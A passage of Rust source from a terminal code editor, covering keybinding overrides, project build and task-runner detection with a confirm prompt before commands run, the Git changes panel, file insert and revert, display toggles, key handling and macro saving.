        let Some(path) = path else {
            return;
        };
        if let Err(e) = vix_keybindings::user_bindings::remove(path, &key_token) {
            self.messages
                .error(t!("msg.keybinding_save_failed", error = e.to_string()).to_string());
            return;
        }
        self.resolve_key_overrides();
        self.refresh_keybinding_editor();
        self.messages
            .info(t!("msg.keybinding_reset", token = key_token).to_string());
    }

    /// The persisted/script key-binding override choke point (T104i),
    /// run between `org_table_key` and every keymap's own dispatch — the
    /// *only* new call site, covering all 14 keymaps at once (see
    /// `crates/vix-keybindings/spec/index.md`'s "One choke point"/
    /// "Override layer"). Builds the incoming key's plain `vix-macros`
    /// token — the shared grammar every override source is authored in,
    /// not any single keymap's own Shift-bit-explicit convention — and
    /// looks it up in `self.key_overrides`. Returns true if consumed.
    fn override_key(&mut self, key: KeyEvent) -> bool {
        let token = crate::macros::encode_key(key);
        if token.is_empty() {
            return false;
        }
        if let Some(action) = self.key_overrides.get(&token).cloned() {
            self.run_action(&action);
            return true;
        }
        false
    }

    // ----- Project (vix-tasks wiring) --------------------------------------
    //
    // `vix-tasks` provides the pure logic (project-type detection, lifecycle
    // command resolution, task discovery/merging, subprojects, history
    // policy, test-at-point); everything host-side — filesystem
    // reads, the confirm prompt, running commands, and persistence — lives
    // here. Two-tier persistence: the shareable `<root>/.vix/project.toml`
    // override (`App::load_project_override`), and the private per-user
    // cache/history in the session store (`App::project_command_cache`/
    // `project_history`, lazily loaded by `ensure_project_session_loaded`
    // and saved in `save_session`).

    /// Copy `prior`'s persisted project cache/history/last-command into `ws`.
    /// Called by `save_session` before any in-memory overlay so a run that
    /// never touches a `project.*` action carries the previous save forward
    /// instead of overwriting it with empty defaults.
    fn carry_forward_project_fields(
        ws: &mut crate::session::WorkspaceSession,
        prior: &crate::session::WorkspaceSession,
    ) {
        ws.project_cmd_configure
            .clone_from(&prior.project_cmd_configure);
        ws.project_cmd_compile
            .clone_from(&prior.project_cmd_compile);
        ws.project_cmd_test.clone_from(&prior.project_cmd_test);
        ws.project_cmd_install
            .clone_from(&prior.project_cmd_install);
        ws.project_cmd_package
            .clone_from(&prior.project_cmd_package);
        ws.project_cmd_run.clone_from(&prior.project_cmd_run);
        ws.project_history_configure
            .clone_from(&prior.project_history_configure);
        ws.project_history_compile
            .clone_from(&prior.project_history_compile);
        ws.project_history_test
            .clone_from(&prior.project_history_test);
        ws.project_history_install
            .clone_from(&prior.project_history_install);
        ws.project_history_package
            .clone_from(&prior.project_history_package);
        ws.project_history_run
            .clone_from(&prior.project_history_run);
        ws.project_last_command
            .clone_from(&prior.project_last_command);
    }

    /// Load the shareable per-project lifecycle command override from
    /// `<root>/.vix/project.toml` (a per-project override file — meant to be
    /// checked into the repo and shared with a team). Missing file or
    /// unparseable TOML both fall through to an all-`None` override,
    /// matching `crate::tasks::load`'s "missing/bad file → empty" convention.
    fn load_project_override(&self) -> crate::tasks::lifecycle::LifecycleCommands {
        // Shape of `.vix/project.toml`: one optional command per lifecycle stage; unset stages
        // fall back to the detected project type's defaults.
        #[derive(serde::Deserialize, Default)]
        struct ProjectOverrideFile {
            configure: Option<String>,
            compile: Option<String>,
            test: Option<String>,
            install: Option<String>,
            package: Option<String>,
            run: Option<String>,
        }
        let path = self.root.join(".vix").join("project.toml");
        let Ok(text) = crate::authority::current().read_to_string(&path) else {
            return crate::tasks::lifecycle::LifecycleCommands::default();
        };
        let parsed: ProjectOverrideFile = toml::from_str(&text).unwrap_or_default();
        crate::tasks::lifecycle::LifecycleCommands {
            configure: parsed.configure,
            compile: parsed.compile,
            test: parsed.test,
            install: parsed.install,
            package: parsed.package,
            run: parsed.run,
        }
    }

    /// The names of every entry directly inside `dir`, or empty on any error
    /// (missing directory, permissions, …).
    fn dir_entry_names(dir: &Path) -> Vec<String> {
        let Ok(entries) = crate::authority::current().read_dir(dir) else {
            return Vec::new();
        };
        entries
            .iter()
            .filter_map(|e| e.name().to_str().map(str::to_string))
            .collect()
    }

    /// Detect the registered `vix-tasks` project type(s) for `dir` by
    /// marker-file presence, additionally inspecting `pyproject.toml`'s
    /// content (when present) to tell `python-poetry` apart from a generic
    /// PEP 621/Flit/Hatch project.
    fn detect_project_types_at(
        dir: &Path,
    ) -> Vec<&'static crate::tasks::project_type::ProjectType> {
        let names = Self::dir_entry_names(dir);
        let refs: Vec<&str> = names.iter().map(String::as_str).collect();
        let pyproject = if refs.contains(&"pyproject.toml") {
            crate::authority::current()
                .read_to_string(&dir.join("pyproject.toml"))
                .ok()
        } else {
            None
        };
        let contents: Vec<(&str, &str)> = pyproject
            .as_deref()
            .map(|body| ("pyproject.toml", body))
            .into_iter()
            .collect();
        crate::tasks::project_type::detect_project_types_with_content(&refs, &contents)
    }

    /// Resolve the effective lifecycle command for `slot` at `dir`: detect
    /// `dir`'s project type(s), merge their defaults, then apply the
    /// `.vix/project.toml` override and the session's resolved-command
    /// cache — `crate::tasks::lifecycle`'s own documented precedence.
    /// The override and cache are always the workspace root's (this crate
    /// keeps one flat override/cache per workspace, not one per
    /// subproject), so `project.subproject.*` actions only vary the
    /// *default* by directory.
    fn resolve_lifecycle(&mut self, slot: ProjectSlot, dir: &Path) -> Option<String> {
        self.ensure_project_session_loaded();
        let types = Self::detect_project_types_at(dir);
        let mut default = crate::tasks::lifecycle::default_lifecycle(&types);
        // A CMake workspace root resolves its slots from the chosen preset,
        // build type and targets (T799); a CMake subproject keeps the static
        // `cmake -S . -B build` defaults, run in its own directory.
        if dir == self.root && types.iter().any(|t| t.name == "cmake") {
            default = self.cmake_lifecycle_over(default);
        }
        let over = self.load_project_override();
        let effective = crate::tasks::lifecycle::effective_lifecycle(
            &default,
            &over,
            &self.project_command_cache,
        );
        slot.get(&effective)
    }

    /// Open the confirm/edit prompt for `slot`, resolved at `dir` (the
    /// workspace root for the top-level `project.*` actions, or a
    /// subproject's directory for `project.subproject.*`). Reports and
    /// stops when the slot has no command for this project type.
    fn open_project_command_prompt(&mut self, slot: ProjectSlot, dir: Option<PathBuf>) {
        let detect_dir = dir.clone().unwrap_or_else(|| self.root.clone());
        if slot == ProjectSlot::Configure
            && dir.is_none()
            && crate::authority::current().is_file(&self.root.join(crate::tasks::cmake::MARKER))
        {
            // The configure that follows answers the File API queries (T799).
            self.cmake_prepare_queries();
        }
        let Some(cmd) = self.resolve_lifecycle(slot, &detect_dir) else {
            self.status = t!("status.project_no_command").to_string();
            return;
        };
        self.pending_project_command = Some(PendingProjectCommand { slot, dir });
        self.prompt = Some(
            Prompt::new(
                PromptKind::ProjectCommand,
                t!(slot.prompt_title_key()).to_string(),
            )
            .with_input(cmd),
        );
    }

    /// Handle the completed `project.*`/`project.subproject.*` confirm
    /// prompt: run the (possibly edited) command, cache it as this slot's
    /// new resolved command, and push it onto the slot's history and the
    /// project's last-command-of-any-kind.
    fn accept_project_command_prompt(&mut self, input: &str) {
        let Some(pending) = self.pending_project_command.take() else {
            return;
        };
        let cmd = input.trim();
        if cmd.is_empty() {
            return;
        }
        let dir = pending.dir.clone().unwrap_or_else(|| self.root.clone());
        self.run_command_in(&dir, cmd);
        pending
            .slot
            .set(&mut self.project_command_cache, Some(cmd.to_string()));
        crate::tasks::history::push_history(
            pending.slot.history_mut(&mut self.project_history),
            cmd.to_string(),
            crate::tasks::history::DuplicatePolicy::IgnoreConsecutive,
        );
        self.remember_last_project_run(cmd.to_string(), &dir, None);
    }

    /// Record `command` as the last project command of any kind, with the
    /// directory it ran in and its problem matcher (`None` is `auto`), for
    /// Repeat Last Task (T817).
    pub(super) fn remember_last_project_run(
        &mut self,
        command: String,
        dir: &Path,
        matcher: Option<crate::tasks::matcher::MatcherSpec>,
    ) {
        self.project_last_run = Some(LastProjectRun {
            command: command.clone(),
            dir: dir.to_path_buf(),
            matcher,
        });
        self.project_last_command = Some(command);
    }

    /// Re-run the most recently run project command of any kind (a lifecycle
    /// command or a named task) — `project.repeat_last_task` — in the
    /// directory and with the problem matcher it first ran with, whichever
    /// file is active now (T817). A command known only from the session
    /// store runs at the workspace root with `auto`.
    fn repeat_last_project_task(&mut self) {
        self.ensure_project_session_loaded();
        let Some(cmd) = self.project_last_command.clone() else {
            self.status = t!("status.project_no_last_command").to_string();
            return;
        };
        let (dir, matcher) = match &self.project_last_run {
            Some(run) if run.command == cmd && run.dir.starts_with(&self.root) => {
                (run.dir.clone(), run.matcher.clone())
            }
            _ => (self.root.clone(), None),
        };
        self.pending_matcher = matcher;
        self.run_command_in(&dir, &cmd);
    }

    /// Clear the session's cached lifecycle commands for this workspace root
    /// — `project.discard_command_cache`. Leaves history and the
    /// `.vix/project.toml` override untouched.
    fn discard_project_command_cache(&mut self) {
        self.ensure_project_session_loaded();
        self.project_command_cache = crate::tasks::lifecycle::LifecycleCommands::default();
        self.status = t!("status.project_cache_discarded").to_string();
    }

    /// Read whichever discovered-task manifests are present at `dir` and
    /// return the merged `Discovered`-tier tasks (all seven sources
    /// `vix-tasks` supports). Cheap existence checks before each read.
    fn discovered_tasks_at(dir: &Path) -> Vec<crate::tasks::task::NamedTask> {
        let auth = crate::authority::current();
        let read = |name: &str| auth.read_to_string(&dir.join(name)).ok();
        let mut out = Vec::new();
        if let Some(body) = read("package.json") {
            let names = Self::dir_entry_names(dir);
            let refs: Vec<&str> = names.iter().map(String::as_str).collect();
            let manager = crate::tasks::project_type::detect_package_manager(&refs);
            out.extend(crate::tasks::discover_npm::discover_npm_scripts(
                &body, manager,
            ));
        }
        if let Some(body) = read("deno.json").or_else(|| read("deno.jsonc")) {
            out.extend(crate::tasks::discover_deno::discover_deno_tasks(&body));
        }
        if let Some(body) = read("composer.json") {
            out.extend(crate::tasks::discover_composer::discover_composer_scripts(
                &body,
            ));
        }
        if let Some(body) = read("justfile")
            .or_else(|| read(".justfile"))
            .or_else(|| read("Justfile"))
        {
            out.extend(crate::tasks::discover_just::discover_just_recipes(&body));
        }
        if let Some(body) = read("Taskfile.yml").or_else(|| read("Taskfile.yaml")) {
            out.extend(crate::tasks::discover_taskfile::discover_taskfile_tasks(
                &body,
            ));
        }
        // Rake: the top-level `Rakefile` plus any `*.rake` files directly at
        // the root or under `rakelib/` — a practical subset of "the Rakefile
        // plus any .rake files", not an exhaustive recursive scan.
        let mut rakefiles: Vec<(String, String)> = Vec::new();
        if let Some(body) = read("Rakefile") {
            rakefiles.push(("Rakefile".to_string(), body));
        }
        let is_rake_file = |name: &str| {
            Path::new(name)
                .extension()
                .is_some_and(|e| e.eq_ignore_ascii_case("rake"))
        };
        for name in Self::dir_entry_names(dir) {
            if is_rake_file(&name)
                && let Some(body) = read(&name)
            {
                rakefiles.push((name, body));
            }
        }
        let rakelib = dir.join("rakelib");
        if auth.is_dir(&rakelib) {
            for name in Self::dir_entry_names(&rakelib) {
                if is_rake_file(&name)
                    && let Ok(body) = auth.read_to_string(&rakelib.join(&name))
                {
                    rakefiles.push((format!("rakelib/{name}"), body));
                }
            }
        }
        if !rakefiles.is_empty() {
            let use_bundler = auth.is_file(&dir.join("Gemfile"));
            let refs: Vec<(&str, &str)> = rakefiles
                .iter()
                .map(|(n, b)| (n.as_str(), b.as_str()))
                .collect();
            out.extend(crate::tasks::discover_rake::discover_rake_tasks(
                &refs,
                use_bundler,
            ));
        }
        if let Some(body) = read("Makefile")
            .or_else(|| read("makefile"))
            .or_else(|| read("GNUmakefile"))
        {
            out.extend(crate::tasks::discover_make::discover_make_targets(&body));
        }
        out
    }

    /// Open the merged task chooser (`project.run_task`): user-configured
    /// tasks (`tasks.toml`) plus discovered tasks from any present
    /// manifests, merged with `crate::tasks::task::merge_tasks`. The
    /// project-type tier is always empty — `crate::tasks::ProjectType`
    /// carries no named tasks of its own, only the six lifecycle slots (see
    /// `crates/vix-tasks/spec/index.md`).
    fn open_project_run_task(&mut self) {
        let user = crate::tasks::task::from_vix_tasks(&crate::tasks::load(&self.root));
        let discovered = Self::discovered_tasks_at(&self.root);
        let merged = crate::tasks::task::merge_tasks(&[], &user, &discovered);
        if merged.is_empty() {
            self.status = t!("status.no_tasks").to_string();
            return;
        }
        self.chooser.open_task(TaskChooser {
            tasks: merged,
            selected: 0,
        });
    }

    /// Resolve the test at the active tab's cursor line
    /// (`crate::tasks::test_at_point`) and run it immediately, with no
    /// confirm prompt — matching the manual's own "runs it right away"
    /// behavior for this one command, since re-confirming would defeat the
    /// point of a fast "run the test under my cursor" binding. Does not
    /// touch the project command cache or history — this command
    /// deliberately keeps its own note.
    fn project_test_at_point(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
            return;
        };
        let Some(path) = tab.path.clone() else {
            self.status = t!("status.project_test_no_file").to_string();
            return;
        };
        let ext = path
            .extension()
            .and_then(|e| e.to_str())
            .unwrap_or("")
            .to_string();
        let rel = self
            .path_under_root(&path)
            .as_deref()
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let text = tab.text();
        let lines: Vec<&str> = text.lines().collect();
        let cursor_line = tab.editor.cursor_line();
        match crate::tasks::test_at_point::test_at_point(
            &ext,
            &rel,
            &lines,
            cursor_line,
            crate::tasks::test_at_point::TestFrameworkHint::Unknown,
        ) {
            Some(m) => self.start_test_run(&m.command, test_panel::TestRunMode::Merge),
            None => self.status = t!("status.project_no_test_at_point").to_string(),
        }
    }

    /// The rows the Git changes panel lists: the cached status filtered by
    /// the panel's scope (T800d).
    pub(crate) fn git_panel_rows(&self) -> Vec<&crate::git::FileStatus> {
        let rows: Vec<&crate::git::FileStatus> = self
            .git_status
            .iter()
            .filter(|s| self.git_panel_scope.contains(&s.path))
            .collect();
        // T941: with named changelists, the rows come list by list.
        if !self.changelists.has_named() {
            return rows;
        }
        self.changelists
            .group(&rows)
            .into_iter()
            .flat_map(|(_, files)| files)
            .collect()
    }

    /// A changelist's name as shown (T941): the default list's (the empty
    /// name) is translated.
    pub(crate) fn changelist_label_text(name: &str) -> String {
        if name.is_empty() {
            t!("ui.changelist_default").to_string()
        } else {
            name.to_string()
        }
    }

    /// The lines of the Git changes panel (T941): one per changed file, in
    /// [`App::git_panel_rows`] order, and, once a named changelist exists, a
    /// header before each list's files (every list has one, empty or not).
    pub(crate) fn git_panel_lines(&self) -> Vec<GitPanelLine> {
        let rows: Vec<&crate::git::FileStatus> = self
            .git_status
            .iter()
            .filter(|s| self.git_panel_scope.contains(&s.path))
            .collect();
        if !self.changelists.has_named() {
            return (0..rows.len()).map(GitPanelLine::File).collect();
        }
        let mut out = Vec::new();
        let mut next = 0_usize;
        for (name, files) in self.changelists.group(&rows) {
            let shelved = self.changelists.get(name).map_or(0, |l| l.shelved.len());
            out.push(GitPanelLine::Header {
                name: name.to_string(),
                count: files.len(),
                shelved,
            });
            for _ in files {
                out.push(GitPanelLine::File(next));
                next = next.plus(1);
            }
        }
        out
    }

    /// `path` relative to the workspace root, or `None` outside it (unlike
    /// [`Self::root_relative`], which is for display). Tabs hold canonical paths while
    /// the root may be given through a symlink (macOS's `/var` is one), so
    /// when the plain prefix does not match, both sides are compared
    /// canonicalized (through the workspace's authority); a path that cannot
    /// be canonicalized is compared as it is (T847).
    pub(crate) fn path_under_root(&self, path: &Path) -> Option<PathBuf> {
        relative_under(&self.root, path)
    }

    /// The nearest enclosing subproject for the active tab's file, or `None`
    /// if it has none (no path, or no subproject manifest between it and the
    /// workspace root).
    ///
    /// Walks up from the file's directory to the workspace root, asking the
    /// authority which project-type marker files exist there (one
    /// [`Authority::metadata_batch`](crate::authority::Authority::metadata_batch),
    /// a single round trip on a remote machine), so the answer does not
    /// depend on how much of the file index is built (T800c).
    fn nearest_subproject_for_active_file(&self) -> Option<crate::tasks::subproject::Subproject> {
        let path = self.editor.active_tab().and_then(|t| t.path.clone())?;
        self.nearest_subproject_for(&path)
    }

    /// The nearest enclosing subproject for `path`, walked up through the
    /// authority as [`Self::nearest_subproject_for_active_file`] does (T800c);
    /// also used to watch an open file's subproject manifests for language
    /// servers (T800g).
    pub(super) fn nearest_subproject_for(
        &self,
        path: &Path,
    ) -> Option<crate::tasks::subproject::Subproject> {
        let rel = self
            .path_under_root(path)?
            .to_string_lossy()
            .replace('\\', "/");
        let candidates = crate::tasks::subproject::marker_paths_above(&rel);
        let full: Vec<PathBuf> = candidates.iter().map(|c| self.root.join(c)).collect();
        let refs: Vec<&Path> = full.iter().map(PathBuf::as_path).collect();
        let stats = crate::authority::current().metadata_batch(&refs);
        let present: Vec<&str> = candidates
            .iter()
            .zip(stats)
            .filter(|(_, stat)| stat.as_ref().is_ok_and(crate::authority::FileStat::is_file))
            .map(|(c, _)| c.as_str())
            .collect();
        crate::tasks::subproject::nearest_subproject_from_markers(&rel, &present)
    }

    /// The project-relative directory the palette's file finder is limited
    /// to (set by **Project → Subproject → Find File**), or `None` when it
    /// lists the whole workspace.
    #[must_use]
    pub fn palette_file_scope(&self) -> Option<&str> {
        self.palette_file_scope.as_deref()
    }

    /// `project.subproject.find_file`: open the palette's fuzzy file finder
    /// scoped to the nearest subproject's files, reusing the existing
    /// chooser rather than building a second one.
    fn open_subproject_find_file(&mut self) {
        let Some(sub) = self.nearest_subproject_for_active_file() else {
            self.status = t!("status.project_no_subproject").to_string();
            return;
        };
        let dir = self.root.join(&sub.relative_root);
        self.palette_file_scope = Some(sub.relative_root);
        self.open_palette_seeded("");
        // While the file index is still being built (or was cut short), it
        // may not hold this subproject's files yet: list them from a walk of
        // the subproject's own directory instead (T800c).
        if !self.file_index_complete() {
            self.palette_files_override = Some(Self::walk_first_pass(&dir));
            self.recompute_palette();
        }
    }

    /// `search.subproject` (**Project → Subproject → Search in
    /// Subproject…**, T800d): Search in Workspace with its include-path
    /// filter set to the nearest subproject's directory, so only that
    /// subproject's files are read (34× faster than the whole tree on the T800
    /// fixture). The filter is an ordinary field: clearing it widens the
    /// search back to the workspace.
    fn open_subproject_search(&mut self) {
        let Some(sub) = self.nearest_subproject_for_active_file() else {
            self.status = t!("status.project_no_subproject").to_string();
            return;
        };
        self.picker_preview_cache = None;
        self.build_file_index();
        let mut panel = WorkspaceSearch::new(false);
        panel.include_path = subproject_include_filter(&sub.relative_root);
        self.workspace_search = Some(panel);
        self.run_workspace_search();
    }

    /// `project.subproject.{configure,compile,test,install,package,run}`:
    /// same flow as the top-level lifecycle actions, but project-type
    /// detection and the run's working directory are the nearest enclosing
    /// subproject's, not the workspace root's.
    fn open_subproject_command_prompt(&mut self, slot: ProjectSlot) {
        let Some(sub) = self.nearest_subproject_for_active_file() else {
            self.status = t!("status.project_no_subproject").to_string();
            return;
        };
        let dir = self.root.join(&sub.relative_root);
        self.open_project_command_prompt(slot, Some(dir));
    }

    // ----- Compare With File (diff view) ----------------------------------

    /// Prompt for a file path to compare the active buffer against.
    fn open_compare_prompt(&mut self) {
        if self.editor.active_tab().is_none() {
            return;
        }
        self.prompt = Some(Prompt::new(
            PromptKind::CompareFile,
            t!("prompt.compare_file").to_string(),
        ));
    }

    // ----- Insert File / Revert -------------------------------------------

    /// Prompt for a file whose contents to insert at the cursor.
    fn open_insert_file_prompt(&mut self) {
        if self.editor.active_tab().is_none() {
            return;
        }
        self.prompt = Some(Prompt::new(
            PromptKind::InsertFile,
            t!("prompt.insert_file").to_string(),
        ));
    }

    /// Insert the contents of the file at `input` (resolved relative to the
    /// workspace root) into the active buffer at the cursor.
    fn insert_file_at_cursor(&mut self, input: &str) {
        if input.is_empty() {
            return;
        }
        let path = self.resolve(input);
        let Ok(text) = crate::authority::current().read_to_string_guarded(&path) else {
            self.messages
                .error(t!("msg.open_failed", error = path.display()).to_string());
            return;
        };
        let area = self.layout.editor;
        if self.editor.insert_str(&text, area) {
            self.status = t!("status.inserted_file", path = path.display()).to_string();
        }
    }

    /// Revert the active buffer to its on-disk contents, discarding unsaved
    /// edits. The reload is a single undo step, so a mistaken revert can be
    /// undone; the cursor stays where it still fits.
    fn revert_active(&mut self) {
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        if tab.is_image() {
            return;
        }
        let Some(path) = tab.path.clone() else {
            self.status = t!("status.revert_no_file").to_string();
            return;
        };
        match crate::authority::current().read_to_string_guarded(&path) {
            Ok(content) => {
                let cursor = tab.editor.get_cursor();
                tab.editor.set_content(&content);
                tab.editor.set_cursor(cursor.min(content.chars().count()));
                tab.dirty = false;
                self.status = t!("status.reverted", path = path.display()).to_string();
            }
            Err(e) => self.messages.error(
                // T539 (Run H): this wrongly reused `msg.open_failed`
                // ("Open failed") for a revert -- a different operation with
                // its own, more accurate wording, and (now) the path too.
                t!("msg.revert_failed", path = path.display(), error = e).to_string(),
            ),
        }
    }

    /// Toggle the editor's line-number gutter, driven by the editor panel's own
    /// `toggle_line_numbers`, then mirrored across every tab and persisted.
    fn toggle_editor_line_numbers(&mut self) {
        let fallback = !self
            .editor
            .flags
            .contains(crate::editor::Flags::LINE_NUMBERS);
        let on = self
            .editor
            .active_tab_mut()
            .map_or(fallback, |t| t.editor.toggle_line_numbers());
        self.editor
            .flags
            .set(crate::editor::Flags::LINE_NUMBERS, on);
        self.editor.refresh_line_numbers();
        self.settings.gutter.line_numbers = on;
        self.status = if on {
            t!("status.line_numbers_on")
        } else {
            t!("status.line_numbers_off")
        }
        .to_string();
    }

    /// Turn the current line's text into a comment banner: the title bordered
    /// above and below by a rule of `=`, each prefixed with the language's line
    /// comment. An empty line uses a placeholder title.
    fn comment_banner(&mut self) {
        if self.active_read_only() {
            self.status = t!("status.read_only_blocked").to_string();
            return;
        }
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        if tab.is_image() {
            return;
        }
        let prefix = tab.editor.comment_prefix();
        let line = tab.editor.cursor_line();
        let mut lines: Vec<String> = tab
            .editor
            .get_content()
            .split('\n')
            .map(str::to_string)
            .collect();
        let Some(slot) = lines.get_mut(line) else {
            return;
        };
        let indent: String = slot.chars().take_while(|c| c.is_whitespace()).collect();
        let title = slot.trim();
        let title = if title.is_empty() { "Section" } else { title };
        let rule = "=".repeat(title.chars().count().clamp(8, 60));
        *slot =
            format!("{indent}{prefix} {rule}\n{indent}{prefix} {title}\n{indent}{prefix} {rule}");
        tab.editor.set_content(&lines.join("\n"));
        tab.editor.set_cursor_line(line.plus(1));
        tab.dirty = true;
    }

    /// Whether the active buffer is locked against edits.
    fn active_read_only(&self) -> bool {
        self.editor.active_tab().is_some_and(|t| t.read_only)
    }

    /// Toggle the active buffer's read-only lock.
    fn toggle_read_only(&mut self) {
        let on = if let Some(t) = self.editor.active_tab_mut() {
            t.read_only = !t.read_only;
            t.read_only
        } else {
            return;
        };
        self.status = t!("status.read_only", on = on).to_string();
    }

    /// Toggle relative (hybrid) line numbering, mirrored across every tab and
    /// persisted.
    fn toggle_relative_line_numbers(&mut self) {
        let on = !self.settings.gutter.relative_line_numbers;
        self.settings.gutter.relative_line_numbers = on;
        self.editor
            .flags
            .set(crate::editor::Flags::RELATIVE_LINE_NUMBERS, on);
        self.editor.refresh_line_numbers();
        self.status = t!("status.relative_line_numbers", on = on).to_string();
    }

    /// Toggle the editor's visible-whitespace glyphs, mirrored across every tab
    /// and persisted.
    fn toggle_editor_whitespace(&mut self) {
        let fallback = !self
            .editor
            .flags
            .contains(crate::editor::Flags::SHOW_WHITESPACE);
        let on = self
            .editor
            .active_tab_mut()
            .map_or(fallback, |t| t.editor.toggle_whitespace());
        self.editor
            .flags
            .set(crate::editor::Flags::SHOW_WHITESPACE, on);
        self.editor.refresh_whitespace();
        self.settings.gutter.show_whitespace = on;
        self.status = if on {
            t!("status.whitespace_on")
        } else {
            t!("status.whitespace_off")
        }
        .to_string();
    }

    /// Toggle soft wrap (long lines wrap vs. scroll), mirrored across every tab
    /// and persisted.
    fn toggle_editor_soft_wrap(&mut self) {
        let fallback = !self.editor.flags.contains(crate::editor::Flags::SOFT_WRAP);
        let on = self
            .editor
            .active_tab_mut()
            .map_or(fallback, |t| t.editor.toggle_soft_wrap());
        self.editor.flags.set(crate::editor::Flags::SOFT_WRAP, on);
        self.editor.refresh_soft_wrap();
        self.settings.editor_visual.soft_wrap = on;
        self.status = if on {
            t!("status.soft_wrap_on")
        } else {
            t!("status.soft_wrap_off")
        }
        .to_string();
    }

    // ----- focus handlers -------------------------------------------------

    /// The editor rectangle, clamped to a width the code editor can safely
    /// scroll within (see [`MIN_EDITOR_WIDTH`]).
    fn editor_view(&self) -> Rect {
        let r = self.layout.editor;
        Rect {
            width: r.width.max(MIN_EDITOR_WIDTH),
            height: r.height.max(1),
            ..r
        }
    }

    /// The shared low-level key handler every keymap's plain-typing/navigation
    /// falls through to: a wide dispatch of small, largely independent
    /// early-return guards before the actual key reaches the editor widget.
    fn editor_key(&mut self, key: KeyEvent) {
        // Image tabs are view-only.
        if self.editor.active_tab().is_some_and(Tab::is_image) {
            return;
        }
        // Org view-only keys (drawer fold on Tab, agenda `t`) run ahead of the
        // read-only guard because they never edit the buffer text.
        if self.org_view_key(key) {
            return;
        }
        // `v` in a review tab switches inline / two-pane.
        #[cfg(feature = "git")]
        if self.review_view_key(key) {
            return;
        }
        // Read-only buffers accept navigation but not edits.
        if self.active_read_only() && (Self::is_edit_key(&key) || key.code == KeyCode::Delete) {
            self.status = t!("status.read_only_blocked").to_string();
            return;
        }
        // Capture editor-bound keys into a macro while recording (modal/menu keys
        // never reach here, so they are naturally excluded).
        if self.macro_state == MacroState::Recording {
            self.macro_keys.push(key);
        }
        // While a snippet is expanding, Tab walks its fields and Esc ends it.
        if self.snippet_active() {
            match key.code {
                KeyCode::Tab if !Self::ctrl(&key) && !Self::alt(&key) => {
                    self.snippet_tab();
                    return;
                }
                KeyCode::Esc => {
                    self.snippet_session = None;
                    return;
                }
                _ => {}
            }
        }
        // A Tab or Alt+Tab (M-Tab) right after typing `[[mailto:`/`[[contact:` in
        // an Org buffer opens Org-contacts email/name completion.
        if matches!(key.code, KeyCode::Tab)
            && !Self::ctrl(&key)
            && !Self::shift(&key)
            && self.maybe_complete_org_contact_link()
        {
            return;
        }
        // A plain Tab after a snippet prefix word expands that snippet.
        if matches!(key.code, KeyCode::Tab)
            && !Self::ctrl(&key)
            && !Self::alt(&key)
            && !Self::shift(&key)
            && self.expand_snippet_prefix()
        {
            return;
        }
        let area = self.editor_view();
        match key.code {
            KeyCode::Home => return self.editor.cursor_line_home(),
            KeyCode::End => return self.editor.cursor_line_end(),
            KeyCode::Delete => {
                // Every caret, one undo step (vix-editor-core's `delete`).
                self.editor.delete_forward();
                self.mark_active_dirty();
                return;
            }
            KeyCode::PageUp => {
                self.editor
                    .page_up(usize::from(area.height.minus(2).max(1)));
                return;
            }
            KeyCode::PageDown => {
                self.editor
                    .page_down(usize::from(area.height.minus(2).max(1)));
                return;
            }
            _ => {}
        }

        // Overwrite mode: a plain character types over the one under the cursor
        // (delete it first, then the normal insert below replaces it). Skipped at
        // end-of-line, with a selection, or with multiple carets.
        if self.flags.contains(AppFlags::OVERWRITE)
            && matches!(key.code, KeyCode::Char(_))
            && !Self::ctrl(&key)
            && !Self::alt(&key)
        {
            let over_char = self.editor.active_tab_mut().is_some_and(|t| {
                if t.editor.has_multi_carets()
                    || t.editor.get_selection().is_some_and(|s| !s.is_empty())
                {
                    return false;
                }
                let cur = t.editor.get_cursor();
                let code = t.editor.code_ref();
                let line = code.char_to_line(cur);
                cur < code.line_to_char(line).plus(code.line_len(line))
            });
            if over_char {
                self.editor.delete_forward();
            }
        }

        // Vi/Spacemacs Normal mode (T846): a Ctrl- or Alt-held letter the
        // keymap did not bind must not type itself into the buffer.
        if self.vi_normal_mode() && Self::modified_char_types_itself(&key) {
            return;
        }
        let editing = Self::is_edit_key(&key);
        if let Some(t) = self.editor.active_tab_mut() {
            let _ = t.editor.input(key, &area);
            if editing {
                t.dirty = true;
                t.preview = false;
            }
        }
        self.maybe_auto_signature_help(key.code);
        self.on_type_formatting_after_key(key);
        self.completion_after_key(key);
    }

    /// Auto-trigger signature help right after typing `(` or `,` inside a
    /// call -- LSP servers document these as the conventional trigger
    /// characters. Silent when no server handles the file (unlike the
    /// explicit `lsp.signature_help` action, this is best-effort, not a
    /// deliberate request) -- see `crates/vix-lsp/spec/index.md`'s T123
    /// audit, which found signature help otherwise manual-invoke-only.
    fn maybe_auto_signature_help(&mut self, code: KeyCode) {
        if let KeyCode::Char('(' | ',') = code
            && let Some(path) = self.active_path()
            && self.lsp.handles(&path)
        {
            let (line, character) = self.cursor_lsp_position(&path);
            self.lsp.request_signature_help(&path, line, character);
        }
    }

    /// Replay the recorded macro's editor keys at the current cursor. No-op while
    /// recording or when nothing has been recorded.
    fn play_macro(&mut self) {
        if self.macro_state == MacroState::Recording || self.macro_keys.is_empty() {
            return;
        }
        self.macro_state = MacroState::Playing;
        for key in self.macro_keys.clone() {
            self.editor_key(key);
        }
        self.macro_state = MacroState::Idle;
        self.status = t!("status.macro_played").to_string();
    }

    /// Prompt for a name to save the just-recorded macro under (persisted to
    /// `macros.toml`). No-ops with a status note when nothing was recorded.
    fn begin_save_macro(&mut self) {
        if self.macro_keys.is_empty() {
            self.status = t!("status.macro_empty").to_string();
            return;
        }
        self.prompt = Some(Prompt::new(
            PromptKind::SaveMacro,
            t!("prompt.save_macro").to_string(),
        ));
    }

    /// Persist the recorded macro under `name` to `macros.toml`.
    fn save_macro(&mut self, name: &str) {
        self.save_macro_at(name, Settings::macros_path().as_deref());
    }

    /// Testable core of [`Self::save_macro`] with an explicit macros file path.
    fn save_macro_at(&mut self, name: &str, path: Option<&Path>) {
        let name = name.trim();
        if name.is_empty() || self.macro_keys.is_empty() {
            return;
        }
        let Some(path) = path else {
            return;
        };
        let mac = crate::macros::Macro {
            name: name.to_string(),
            keys: crate::macros::encode(&self.macro_keys),
        };
        match crate::macros::upsert(path, mac) {
            Ok(()) => self.status = t!("status.macro_saved", name = name).to_string(),
            Err(e) => self
                .messages
